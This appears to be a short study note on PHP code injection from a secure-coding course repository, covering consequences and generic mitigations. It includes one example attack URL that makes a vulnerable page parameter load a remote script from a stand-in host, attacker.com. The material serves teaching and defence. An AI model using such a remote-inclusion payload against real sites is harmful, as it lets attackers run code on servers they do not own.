# Intro:

PHP code injections are performed by injecting code into a PHP based application. This is generally possible due to improper handling of the inout data or improper validation. One misconception is that code injection and command injection are the same. When we exploit a code injection we can only perform what the code can, but with command injection we can leverage what the  system commands do.

## Consequences:

The attack is based on the scenario and how insecure the code has been implemented. If we can successfully compromise the application we could impact confidentiality, integrity and accessibility factor. We could get further access to the database connected to the application as well.

If we look at the example url below:
```
http://www.example.com/index.php?page=details.php
```

The parameter `page` gets passed via a `$_GET` method and id there is no validation in the PHP code we could exploit this by asking the application to execute a malicious file:

```
http://www.example.com/index.php?page=http://attacker.com/attack.php
```

![image](https://github.com/theoriginalvisagie/certified-secure-coder-php/assets/67701001/f5138554-9683-4520-8577-4af37f6d6e26)

## Mitigations:

We could use secure PHP frameworks and disable the `eval()` function. Furthermore by adding proper input validation and sanitization we secure our app even more. The last thing we could do is implement output validation.


